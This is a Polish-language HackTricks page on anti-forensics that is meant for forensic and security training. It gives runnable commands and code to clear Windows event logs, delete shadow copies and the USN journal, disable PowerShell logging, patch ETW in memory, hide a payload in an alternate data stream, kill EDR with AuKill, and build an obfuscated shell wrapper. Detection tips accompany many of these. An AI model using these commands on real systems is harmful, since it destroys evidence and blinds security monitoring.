# <span class="translation-source-anchor" id="anti-forensic-techniques"></span>Techniki anty-forensyczne

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="timestamps"></span>Znaczniki czasu

Atakujący może chcieć **zmienić znaczniki czasu plików** , aby uniknąć wykrycia.\
Znaczniki czasu można znaleźć w MFT w atrybutach `$STANDARD_INFORMATION` \_\_ oraz \_\_ `$FILE_NAME`.

Oba atrybuty zawierają 4 znaczniki czasu: **modyfikacji**, **dostępu**, **utworzenia** oraz **modyfikacji wpisu MFT** (MACE lub MACB).

**Eksplorator Windows** i inne narzędzia wyświetlają informacje z **`$STANDARD_INFORMATION`**.

### <span class="translation-source-anchor" id="timestomp---anti-forensic-tool"></span>TimeStomp — narzędzie anty-forensyczne

To narzędzie **modyfikuje** informacje o znacznikach czasu w **`$STANDARD_INFORMATION`** **ale** **nie** informacje w **`$FILE_NAME`**. Dlatego można **zidentyfikować** **podejrzaną** **aktywność**.

### Usnjrnl

**Dziennik USN** (dziennik numerów sekwencji aktualizacji) to funkcja systemu plików NTFS (Windows NT), która śledzi zmiany w woluminie. Narzędzie [**UsnJrnl2Csv**](https://github.com/jschicht/UsnJrnl2Csv) umożliwia analizę tych zmian.

![TimeStomp — narzędzie anty-forensyczne — Usnjrnl: Dziennik USN (dziennik numerów sekwencji aktualizacji) to funkcja systemu plików NTFS (Windows NT), która śledzi zmiany w woluminie. …](<../../images/image (801).png>)

Poprzedni obraz przedstawia **wynik** wyświetlany przez **narzędzie** , w którym można zauważyć, że w pliku **wprowadzono pewne zmiany** .

### $LogFile

**Wszystkie zmiany metadanych w systemie plików są rejestrowane** w procesie znanym jako [rejestrowanie z wyprzedzeniem](https://en.wikipedia.org/wiki/Write-ahead_logging). Zarejestrowane metadane są przechowywane w pliku o nazwie `**$LogFile**`, znajdującym się w katalogu głównym systemu plików NTFS. Do analizy tego pliku i identyfikowania zmian można użyć narzędzi takich jak [LogFileParser](https://github.com/jschicht/LogFileParser).

![Usnjrnl — $LogFile: Wszystkie zmiany metadanych w systemie plików są rejestrowane w procesie znanym jako rejestrowanie z wyprzedzeniem. Zarejestrowane metadane są przechowywane w pliku o nazwie $LogFile, znajdującym się w katalogu głównym…](<../../images/image (137).png>)

Ponownie, w wynikach narzędzia można zobaczyć, że **wprowadzono pewne zmiany**.

Za pomocą tego samego narzędzia można ustalić, **na jaki czas zmieniono znaczniki czasu**:

![Usnjrnl — $LogFile: Za pomocą tego samego narzędzia można ustalić, na jaki czas zmieniono znaczniki czasu](<../../images/image (1089).png>)

- CTIME: czas utworzenia pliku
- ATIME: czas modyfikacji pliku
- MTIME: czas modyfikacji wpisu pliku w MFT
- RTIME: czas dostępu do pliku

### <span class="translation-source-anchor" id="standard_information-and-file_name-comparison"></span>porównanie `$STANDARD_INFORMATION` i `$FILE_NAME`

Innym sposobem identyfikacji podejrzanie zmodyfikowanych plików jest porównanie czasu w obu atrybutach w celu wykrycia **niezgodności**.

### <span class="translation-source-anchor" id="nanoseconds"></span>Nanosekundy

Znaczniki czasu **NTFS** mają **precyzję** **100 nanosekund**. Dlatego znalezienie plików ze znacznikami czasu takimi jak 2010-10-10 10:10:**00.000:0000 jest bardzo podejrzane**.

### <span class="translation-source-anchor" id="setmace---anti-forensic-tool"></span>SetMace — narzędzie antyforensyczne

To narzędzie może modyfikować oba atrybuty: `$STARNDAR_INFORMATION` i `$FILE_NAME`. Jednak od czasów Windows Vista do modyfikacji tych informacji niezbędny jest uruchomiony system operacyjny.

## <span class="translation-source-anchor" id="data-hiding"></span>Ukrywanie danych

NFTS używa klastrów i minimalnego rozmiaru informacji. Oznacza to, że jeśli plik zajmuje półtora klastra, **pozostała połowa nie zostanie wykorzystana** do momentu usunięcia pliku. Można wtedy **ukryć dane w tej niewykorzystanej przestrzeni**.

Istnieją narzędzia, takie jak slacker, które umożliwiają ukrywanie danych w tej „ukrytej” przestrzeni. Analiza `$logfile` i `$usnjrnl` może jednak wykazać, że dodano pewne dane:

![SetMace — narzędzie antyforensyczne — ukrywanie danych: Istnieją narzędzia, takie jak slacker, które umożliwiają ukrywanie danych w tej „ukrytej” przestrzeni. Analiza $logfile i $usnjrnl może jednak wykazać, że...](<../../images/image (1060).png>)

Następnie można odzyskać niewykorzystaną przestrzeń za pomocą narzędzi takich jak FTK Imager. Należy pamiętać, że tego rodzaju narzędzia mogą zapisywać zawartość w postaci zniekształconej lub nawet zaszyfrowanej.

## UsbKill

To narzędzie **wyłącza komputer po wykryciu dowolnej zmiany w portach USB** .\
Można je wykryć, sprawdzając uruchomione procesy i **analizując każdy uruchomiony skrypt Pythona**.

## <span class="translation-source-anchor" id="live-linux-distributions"></span>Dystrybucje Linuxa uruchamiane z nośnika Live

Te dystrybucje są **uruchamiane w pamięci** RAM. Można je wykryć wyłącznie **w przypadku zamontowania systemu plików NTFS z uprawnieniami do zapisu**. Jeśli zostanie zamontowany tylko z uprawnieniami do odczytu, wykrycie włamania nie będzie możliwe.

## <span class="translation-source-anchor" id="secure-deletion"></span>Bezpieczne usuwanie

[https://github.com/Claudio-C/awesome-data-sanitization](https://github.com/Claudio-C/awesome-data-sanitization)

### <span class="translation-source-anchor" id="delayed-windows-self-deletion"></span>Opóźnione samousuwanie w systemie Windows

Uruchomiony obraz systemu Windows może być zablokowany, gdy jego proces jest aktywny. Proces może zlecić usunięcie podrzędnemu procesowi `cmd.exe`, użyć polecenia `choice` jako czasomierza i zakończyć działanie, zanim powłoka wykona `del`. Opóźnienie pozwala pierwotnemu procesowi zwolnić uchwyt do obrazu; jeśli ścieżka zawiera spacje, należy ją ująć w cudzysłowy.<sup>[[6]](#references)[[7]](#references)[[8]](#references)</sup>

```cmd
cmd.exe /C choice /C Y /N /D Y /T 6 ^>nul ^& Del /F /Q "<full-path-of-current-executable>"
```

Gdy ten ciąg jest przekazywany bezpośrednio jako argument do `cmd.exe`, a nie wpisywany w innym interaktywnym wierszu polecenia `cmd`, użyj `&` zamiast `^&` i `>nul` zamiast `^>nul`. Usuwa to wpis katalogu; **nie jest to bezpieczne wymazywanie** i nie usuwa śladów uruchomienia, zadań, dziennika systemu plików ani innych śladów kryminalistycznych. Wyszukaj krótkotrwałe procesy potomne `cmd.exe`, których wiersz poleceń zawiera `choice /T`, `Del` oraz ścieżkę obrazu procesu nadrzędnego.<sup>[[6]](#references)[[7]](#references)[[8]](#references)</sup>

## <span class="translation-source-anchor" id="windows-configuration"></span>Konfiguracja systemu Windows

Można wyłączyć kilka metod rejestrowania zdarzeń w systemie Windows, aby znacznie utrudnić analizę kryminalistyczną.

### <span class="translation-source-anchor" id="disable-timestamps---userassist"></span>Wyłączanie znaczników czasu — UserAssist

To klucz rejestru, który przechowuje daty i godziny uruchomienia przez użytkownika każdego pliku wykonywalnego.

Wyłączenie UserAssist wymaga dwóch kroków:

1. Ustaw oba klucze rejestru (`HKEY_CURRENT_USER\SOFTWARE\Microsoft\Windows\CurrentVersion\Explorer\Advanced\Start_TrackProgs` i `HKEY_CURRENT_USER\SOFTWARE\Microsoft\Windows\CurrentVersion\Explorer\Advanced\Start_TrackEnabled`) na zero, aby zasygnalizować, że chcemy wyłączyć UserAssist.
2. Wyczyść poddrzewa rejestru o nazwach podobnych do `HKEY_CURRENT_USER\Software\Microsoft\Windows\CurrentVersion\Explorer\UserAssist\<hash>`.

### <span class="translation-source-anchor" id="disable-timestamps---prefetch"></span>Wyłączanie znaczników czasu — Prefetch

Funkcja ta zapisuje informacje o uruchomionych aplikacjach, aby poprawić wydajność systemu Windows. Może jednak być również przydatna w analizie kryminalistycznej.

- Uruchom `regedit`
- Wybierz ścieżkę pliku `HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Control\SessionManager\Memory Management\PrefetchParameters`
- Kliknij prawym przyciskiem myszy pozycje `EnablePrefetcher` i `EnableSuperfetch`
- Wybierz dla każdej z nich opcję Modyfikuj, aby zmienić wartość z 1 (lub 3) na 0
- Uruchom ponownie

### <span class="translation-source-anchor" id="disable-timestamps---last-access-time"></span>Wyłączanie znaczników czasu — Last Access Time

Za każdym razem, gdy folder jest otwierany z woluminu NTFS na serwerze Windows NT, system **aktualizuje pole znacznika czasu w każdym wyświetlonym folderze**; pole to nosi nazwę czasu ostatniego dostępu. Na intensywnie używanym woluminie NTFS może to wpływać na wydajność.

1. Otwórz Edytor rejestru (Regedit.exe).
2. Przejdź do `HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Control\FileSystem`.
3. Znajdź wpis `NtfsDisableLastAccessUpdate`. Jeśli go nie ma, dodaj wartość DWORD i ustaw ją na 1, aby wyłączyć ten proces.
4. Zamknij Edytor rejestru i uruchom ponownie serwer.

### <span class="translation-source-anchor" id="delete-usb-history"></span>Usuń historię USB

Wszystkie **wpisy urządzeń USB** są przechowywane w rejestrze systemu Windows, w kluczu rejestru **USBSTOR** , który zawiera podklucze tworzone po każdym podłączeniu urządzenia USB do komputera stacjonarnego lub laptopa. Ten klucz znajduje się tutaj: H`KEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Enum\USBSTOR`. **Usunięcie go** spowoduje skasowanie historii USB.\
Możesz również użyć narzędzia [**USBDeview**](https://www.nirsoft.net/utils/usb_devices_view.html), aby upewnić się, że zostały usunięte (i je usunąć).

Innym plikiem przechowującym informacje o urządzeniach USB jest `setupapi.dev.log` w folderze `C:\Windows\INF`. Ten plik również należy usunąć.

### <span class="translation-source-anchor" id="disable-shadow-copies"></span>Wyłączanie kopii w tle

**Wyświetl** kopie w tle za pomocą polecenia `vssadmin list shadowstorage`\
**Usuń** je, uruchamiając polecenie `vssadmin delete shadow`

Możesz też usunąć je za pomocą interfejsu graficznego, wykonując kroki opisane w [https://www.ubackup.com/windows-10/how-to-delete-shadow-copies-windows-10-5740.html](https://www.ubackup.com/windows-10/how-to-delete-shadow-copies-windows-10-5740.html)

Aby wyłączyć kopie w tle, wykonaj [opisane tutaj kroki](https://support.waters.com/KB_Inf/Other/WKB15560_How_to_disable_Volume_Shadow_Copy_Service_VSS_in_Windows):

1. Otwórz program Usługi, wpisując „services” w polu wyszukiwania tekstu po kliknięciu przycisku Start systemu Windows.
2. Na liście znajdź pozycję „Kopia woluminów w tle”, zaznacz ją, a następnie kliknij ją prawym przyciskiem myszy i wybierz Właściwości.
3. Z menu rozwijanego „Typ uruchomienia” wybierz opcję Wyłączony, a następnie potwierdź zmianę, klikając Zastosuj i OK.

Można również zmienić w rejestrze konfigurację określającą, które pliki będą kopiowane do kopii w tle `HKLM\SYSTEM\CurrentControlSet\Control\BackupRestore\FilesNotToSnapshot`

### <span class="translation-source-anchor" id="overwrite-deleted-files"></span>Nadpisywanie usuniętych plików

- Możesz użyć **narzędzia systemu Windows**: `cipher /w:C`. Polecenie to spowoduje, że cipher usunie wszelkie dane z dostępnego, nieużywanego miejsca na dysku C.
- Możesz również użyć narzędzi takich jak [**Eraser**](https://eraser.heidi.ie)

### <span class="translation-source-anchor" id="delete-windows-event-logs"></span>Usuwanie dzienników zdarzeń systemu Windows

- Windows + R --> eventvwr.msc --> Rozwiń „Dzienniki systemu Windows” --> Kliknij prawym przyciskiem myszy każdą kategorię i wybierz „Wyczyść dziennik”
- `for /F "tokens=*" %1 in ('wevtutil.exe el') DO wevtutil.exe cl "%1"`
- `Get-EventLog -LogName * | ForEach { Clear-EventLog $_.Log }`

### <span class="translation-source-anchor" id="disable-windows-event-logs"></span>Wyłączanie dzienników zdarzeń systemu Windows

- `reg add 'HKLM\\SYSTEM\\CurrentControlSet\\Services\\eventlog' /v Start /t REG_DWORD /d 4 /f`
- W sekcji Usługi wyłącz usługę „Dziennik zdarzeń systemu Windows”
- `WEvtUtil.exec clear-log` lub `WEvtUtil.exe cl`

### <span class="translation-source-anchor" id="disable-usnjrnl"></span>Wyłączanie $UsnJrnl

- `fsutil usn deletejournal /d c:`

---

## <span class="translation-source-anchor" id="advanced-logging--trace-tampering-2023-2025"></span>Zaawansowane logowanie i manipulowanie śledzeniem (2023–2025)

### <span class="translation-source-anchor" id="powershell-scriptblockmodule-logging"></span>Rejestrowanie bloków skryptu/modułów PowerShell

Nowsze wersje systemów Windows 10/11 i Windows Server przechowują **obszerne artefakty kryminalistyczne PowerShell** w
`Microsoft-Windows-PowerShell/Operational` (zdarzenia 4104/4105/4106).  
Atakujący mogą je wyłączać lub usuwać w czasie rzeczywistym:

```powershell
# Turn OFF ScriptBlock & Module logging (registry persistence)
New-ItemProperty -Path "HKLM:\\SOFTWARE\\Microsoft\\PowerShell\\3\\PowerShellEngine" \
                 -Name EnableScriptBlockLogging -Value 0 -PropertyType DWord -Force
New-ItemProperty -Path "HKLM:\\SOFTWARE\\Policies\\Microsoft\\Windows\\PowerShell\\ModuleLogging" \
                 -Name EnableModuleLogging -Value 0 -PropertyType DWord -Force

# In-memory wipe of recent PowerShell logs
Get-WinEvent -LogName 'Microsoft-Windows-PowerShell/Operational' |
  Remove-WinEvent               # requires admin & Win11 23H2+
```

Obrońcy powinni monitorować zmiany tych kluczy rejestru oraz masowe usuwanie zdarzeń PowerShell.

### <span class="translation-source-anchor" id="etw-event-tracing-for-windows-patch"></span>Łatanie ETW (Event Tracing for Windows)

Produkty zabezpieczające punkty końcowe w dużym stopniu polegają na ETW. Popularna metoda omijania zabezpieczeń w 2024 r. polega na
zmodyfikowaniu w pamięci `ntdll!EtwEventWrite`/`EtwEventWriteFull`, tak aby każde wywołanie ETW zwracało `STATUS_SUCCESS`
bez wygenerowania zdarzenia:<sup>[[5]](#references)</sup>

```c
// 0xC3 = RET on x64
unsigned char patch[1] = { 0xC3 };
WriteProcessMemory(GetCurrentProcess(),
                   GetProcAddress(GetModuleHandleA("ntdll.dll"), "EtwEventWrite"),
                   patch, sizeof(patch), NULL);
```

Publicznie dostępne PoC (np. `EtwTiSwallow`) implementują tę samą technikę w PowerShellu lub C++.  
Ponieważ poprawka dotyczy tylko **danego procesu**, systemy EDR działające w innych procesach mogą jej nie wykryć.<sup>[[5]](#references)</sup>
Wykrywanie: porównaj `ntdll` w pamięci z wersją na dysku albo zainstaluj hook przed przejściem do trybu użytkownika.

### <span class="translation-source-anchor" id="alternate-data-streams-ads-revival"></span>Powrót alternatywnych strumieni danych (ADS)

W kampaniach złośliwego oprogramowania z 2023 r. (np. modułach ładujących **FIN12** ) zaobserwowano umieszczanie plików binarnych drugiego etapu
w ADS, aby ukryć je przed tradycyjnymi skanerami:

```cmd
rem Hide cobalt.bin inside an ADS of a PDF
type cobalt.bin > report.pdf:win32res.dll
rem Execute directly
wmic process call create "cmd /c report.pdf:win32res.dll"
```

Wylicz strumienie za pomocą `dir /R`, `Get-Item -Stream *` lub narzędzia Sysinternals `streams64.exe`.
Skopiowanie pliku hosta na FAT/exFAT lub przez SMB usunie ukryty strumień, co może pomóc
śledczym odzyskać ładunek.

### <span class="translation-source-anchor" id="byovd--aukill-2023"></span>BYOVD i „AuKill” (2023)

Ataki typu Bring-Your-Own-Vulnerable-Driver są obecnie rutynowo wykorzystywane do **działań antyforensycznych** podczas włamań z użyciem oprogramowania ransomware
.  
Narzędzie open source **AuKill** ładuje podpisany, ale podatny sterownik (`procexp152.sys`), aby
zawiesić lub zakończyć działanie systemów EDR i czujników kryminalistycznych **przed szyfrowaniem i niszczeniem dzienników**:<sup>[[1]](#references)</sup>

```cmd
AuKill.exe -e "C:\\Program Files\\Windows Defender\\MsMpEng.exe"
AuKill.exe -k CrowdStrike
```

Sterownik jest później usuwany, pozostawiając minimalną ilość śladów.<sup>[[1]](#references)</sup>  
Środki zaradcze: włącz listę blokowanych podatnych sterowników Microsoft (HVCI/SAC)
i ustaw alerty dotyczące tworzenia usług jądra ze ścieżek zapisywalnych przez użytkownika.

---

## <span class="translation-source-anchor" id="linux-anti-forensics-self-patching-and-cloud-c2-20232025"></span>Antyforensyka w systemie Linux: samodzielne poprawianie i chmurowe C2 (2023–2025)

### <span class="translation-source-anchor" id="selfpatching-compromised-services-to-reduce-detection-linux"></span>Samodzielne poprawianie zaatakowanych usług w celu ograniczenia wykrycia (Linux)
Przeciwnicy coraz częściej „samodzielnie poprawiają” usługę zaraz po jej wykorzystaniu, aby zapobiec ponownemu wykorzystaniu luki i ograniczyć wykrywanie oparte na podatnościach. Chodzi o zastąpienie podatnych komponentów najnowszymi, oryginalnymi plikami binarnymi/JAR-ami z głównego repozytorium, tak aby skanery zgłaszały, że host został załatany, podczas gdy mechanizmy utrwalania dostępu i C2 nadal działają.<sup>[[3]](#references)</sup>

Przykład: zdalne wykonanie kodu w Apache ActiveMQ OpenWire (CVE‑2023‑46604).<sup>[[3]](#references)[[4]](#references)</sup>
- Po uzyskaniu dostępu napastnicy pobrali oryginalne pliki JAR z Maven Central (repo1.maven.org), usunęli podatne pliki JAR z instalacji ActiveMQ i ponownie uruchomili brokera.
- Zamknęło to początkową lukę RCE, a jednocześnie zachowało inne przyczółki (zadania cron, zmiany konfiguracji SSH, oddzielne implanty C2).

Przykład operacyjny (ilustracyjny)
```bash
# ActiveMQ install root (adjust as needed)
AMQ_DIR=/opt/activemq
cd "$AMQ_DIR"/lib

# Fetch patched JARs from Maven Central (versions as appropriate)
curl -fsSL -O https://repo1.maven.org/maven2/org/apache/activemq/activemq-client/5.18.3/activemq-client-5.18.3.jar
curl -fsSL -O https://repo1.maven.org/maven2/org/apache/activemq/activemq-openwire-legacy/5.18.3/activemq-openwire-legacy-5.18.3.jar

# Remove vulnerable files and ensure the service uses the patched ones
rm -f activemq-client-5.18.2.jar activemq-openwire-legacy-5.18.2.jar || true
ln -sf activemq-client-5.18.3.jar activemq-client.jar
ln -sf activemq-openwire-legacy-5.18.3.jar activemq-openwire-legacy.jar

# Apply changes without removing persistence
systemctl restart activemq || service activemq restart
```

Wskazówki dotyczące analizy kryminalistycznej i wyszukiwania zagrożeń
- Sprawdź katalogi usług pod kątem nieplanowanych podmian plików binarnych/JAR:
  - Debian/Ubuntu: `dpkg -V activemq` i porównaj skróty plików oraz ścieżki z kopiami w repozytoriach.
  - RHEL/CentOS: `rpm -Va 'activemq*'`
  - Szukaj wersji JAR-ów obecnych na dysku, których nie śledzi menedżer pakietów, oraz dowiązań symbolicznych zaktualizowanych poza standardowym procesem.
- Oś czasu: `find "$AMQ_DIR" -type f -printf '%TY-%Tm-%Td %TH:%TM %p\n' | sort` skoreluj ctime/mtime z okresem naruszenia bezpieczeństwa.
- Historia powłoki/telemetria procesów: ślady użycia `curl`/`wget` do `repo1.maven.org` lub innych sieci CDN z artefaktami, bezpośrednio po początkowym wykorzystaniu luki.
- Zarządzanie zmianami: sprawdzaj, kto zastosował „łatkę” i dlaczego, a nie tylko to, czy obecna jest załatana wersja.

### <span class="translation-source-anchor" id="cloudservice-c2-with-bearer-tokens-and-antianalysis-stagers"></span>C2 w chmurze z tokenami Bearer i modułami ładującymi utrudniającymi analizę
Zaobserwowane techniki łączyły wiele długotrwałych kanałów C2 z pakowaniem utrudniającym analizę:<sup>[[3]](#references)</sup>
- Chronione hasłem moduły ładujące ELF z PyInstaller, utrudniające analizę w piaskownicy i analizę statyczną (np. zaszyfrowane PYZ, tymczasowe rozpakowywanie w `/_MEI*`).
  - Wskaźniki: wyniki wyszukiwania `strings`, takie jak `PyInstaller`, `pyi-archive`, `PYZ-00.pyz`, `MEIPASS`.
  - Artefakty środowiska uruchomieniowego: rozpakowywanie do `/tmp/_MEI*` lub niestandardowych ścieżek `--runtime-tmpdir`.
- C2 oparte na Dropboxie, wykorzystujące zakodowane na stałe tokeny OAuth Bearer
  - Wskaźniki sieciowe: `api.dropboxapi.com` / `content.dropboxapi.com` z `Authorization: Bearer <token>`.
  - Szukaj w danych proxy/NetFlow/Zeek/Suricata wychodzących połączeń HTTPS z obciążeń serwerowych do domen Dropboxa, jeśli te systemy zwykle nie synchronizują plików.
- Równoległy/zapasowy kanał C2 przez tunelowanie (np. Cloudflare Tunnel `cloudflared`), zapewniający kontrolę w razie zablokowania jednego kanału.
  - Wskaźniki na hoście: procesy/jednostki `cloudflared`, konfiguracja w `~/.cloudflared/*.json`, połączenia wychodzące przez port 443 do węzłów brzegowych Cloudflare.

### <span class="translation-source-anchor" id="persistence-and-hardening-rollback-to-maintain-access-linux-examples"></span>Utrzymywanie dostępu i „cofanie utwardzenia zabezpieczeń” (przykłady dla systemu Linux)
Atakujący często łączą samodzielne łatanie z trwałymi sposobami utrzymania dostępu:<sup>[[3]](#references)</sup>
- Cron/Anacron: modyfikacje pliku pośredniczącego `0anacron` w każdym katalogu `/etc/cron.*/` w celu okresowego uruchamiania.
  - Hunt:
    ```bash
    for d in /etc/cron.*; do [ -f "$d/0anacron" ] && stat -c '%n %y %s' "$d/0anacron"; done
    grep -R --line-number -E 'curl|wget|python|/bin/sh' /etc/cron.*/* 2>/dev/null
    ```
- Cofanie utwardzenia konfiguracji SSH: włączanie logowania na konto root i zmienianie domyślnych powłok kont o niskich uprawnieniach.
  - Szukaj włączenia logowania na konto root:
    ```bash
    grep -E '^\s*PermitRootLogin' /etc/ssh/sshd_config
    # flag values like "yes" or overly permissive settings
    ```
  - Szukaj podejrzanych powłok interaktywnych przypisanych do kont systemowych (np. `games`):
    ```bash
    awk -F: '($7 ~ /bin\/(sh|bash|zsh)/ && $1 ~ /^(games|lp|sync|shutdown|halt|mail|operator)$/) {print}' /etc/passwd
    ```
- Losowe, krótkie nazwy artefaktów sygnalizujących (8 literowych znaków), zapisywanych na dysku i łączących się z chmurowym C2:
  - Hunt:
    ```bash
    find / -maxdepth 3 -type f -regextype posix-extended -regex '.*/[A-Za-z]{8}$' \
      -exec stat -c '%n %s %y' {} \; 2>/dev/null | sort
    ```

Obrońcy powinni korelować te artefakty z ekspozycją zewnętrzną i zdarzeniami instalowania poprawek usług, aby wykrywać samodzielne działania naprawcze mające na celu zatarcie śladów i ukrycie początkowego wykorzystania luki.

## <span class="translation-source-anchor" id="static-embedded-shell-execution"></span>Statyczne wykonywanie poleceń przez wbudowaną powłokę

Skrypt opakowujący z wbudowanym interpreterem i implementacjami poleceń może wykonywać obsługiwane operacje powłoki w ramach jednego pliku wykonywalnego, zamiast uruchamiać `/bin/sh` i oddzielne procesy narzędzi. HimitsuShell tworzy taki statyczny plik binarny oparty na musl. W przeciwieństwie do [opakowań SHc](../../linux-hardening/processes-crontab-systemd-dbus/cron-and-systemd-timers.md), jego wbudowane polecenia nie wymagają uruchamiania powłoki systemowej ani oddzielnego procesu narzędzia. Nieobsługiwane polecenia mogą być przekazywane do powłoki systemowej.<sup>[[9]](#references)</sup>

Ogranicza to widoczność procesów powłoki i procesów potomnych `execve`.<sup>[[9]](#references)</sup> Proces opakowujący i jego wywołania systemowe pozostają widoczne przez punkty śledzenia jądra, dlatego twierdzenia projektu o niewidoczności nawet dla śledzenia jądra nie należy traktować dosłownie.<sup>[[9]](#references)[[11]](#references)</sup>

W udokumentowanej kompilacji x86_64 pozostaw plik wejściowy o nazwie `launcher.sh` i skopiuj go do kontenera przed kompilacją. Plik wynikowy to `safeLauncher`:<sup>[[9]](#references)</sup>

```bash
curl -LO https://github.com/HimitsuShell/Himitsu/releases/download/v2.1.0/himitsu_core_x86_64_linux_musl.tar.gz
docker load -i himitsu_core_x86_64_linux_musl.tar.gz
docker run --name himitsu_core -d -it himitsu_core
docker cp launcher.sh himitsu_core:/var/work/
docker exec himitsu_core /var/work/compile.sh
docker cp himitsu_core:/var/work/safeLauncher .
```

Publiczny skrypt `compile.sh` szyfruje skrypt algorytmem AES-256-CTR, szyfruje wartość wygaśnięcia oraz klucze/IV pośrednie algorytmem AES-256-CBC, konwertuje zaszyfrowane pliki na tablice C za pomocą `xxd -i` i łączy je z `lib.bc` przy użyciu `-static -s`. Końcowy klucz szyfrujący i IV są również osadzone, więc zapewnia to ochronę przed pobieżną analizą statyczną, a nie tajemnicę, której nie da się odzyskać.<sup>[[10]](#references)</sup>

Domyślne przebiegi LLVM to `-sobf` i `-sub`. Przed kompilacją edytuj `/var/work/compile.sh`, aby włączyć udokumentowane alternatywy, takie jak spłaszczanie przepływu sterowania (`fla`) lub fałszywy przepływ sterowania (`bcf`).<sup>[[9]](#references)[[10]](#references)</sup>

Przed poleganiem na tym wrapperze sprawdź zgodność skryptów: projekt jest przeznaczony dla składni powłoki POSIX, ostrzega, że skrypty Bash/Zsh mogą nie działać, i informuje, że polecenia spoza wbudowanego zestawu uruchamiają powłokę systemową.<sup>[[9]](#references)</sup>

Analizę spłaszczonego przepływu sterowania opisano w artykule [omijanie spłaszczonego przepływu sterowania za pomocą wąskiego wycinka wykonania](../../reversing/reversing-tools-basic-methods/#bypass-flattened-control-flow-with-a-narrow-execution-slice).

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="references"></span>Źródła

- [1] [Sophos X-Ops – AuKill: uzbrojony podatny sterownik do wyłączania EDR (marzec 2023 r.)](https://news.sophos.com/en-us/2023/03/07/aukill-a-weaponized-vulnerable-driver-for-disabling-edr)
- [2] [Red Canary – Łatanie EtwEventWrite w celu zachowania ukrycia: wykrywanie i poszukiwanie zagrożeń (czerwiec 2024 r.)](https://redcanary.com/blog/etw-patching-detection)
- [3] [Red Canary – Łatanie w celu zapewnienia trwałości: jak złośliwe oprogramowanie DripDropper dla systemu Linux rozprzestrzenia się w chmurze](https://redcanary.com/blog/threat-intelligence/dripdropper-linux-malware/)
- [4] [CVE‑2023‑46604 – RCE w Apache ActiveMQ OpenWire (NVD)](https://nvd.nist.gov/vuln/detail/CVE-2023-46604)
- [5] [Ukrywanie .NET — ETW (Adam Chester / XPN)](https://blog.xpnsec.com/hiding-your-dotnet-etw/)
- [6] [FortiGuard Labs – Odkrycie wariantu SectopRAT osadzonego w legalnym oprogramowaniu](https://www.fortinet.com/blog/threat-research/uncovering-a-sectoprat-variant-embedded-in-legitimate-software)
- [7] [Microsoft Learn – polecenie choice](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/choice)
- [8] [Microsoft Learn – polecenie del](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/del)
- [9] [Plik README projektu HimitsuShell](https://github.com/HimitsuShell/HimitsuShell)
- [10] [Skrypt kompilacji HimitsuShell](https://github.com/HimitsuShell/HimitsuShell/blob/main/inside_container/compile.sh)
- [11] [Histogramy zdarzeń jądra Linuxa i śledzenie wywołań systemowych](https://docs.kernel.org/trace/histogram.html)
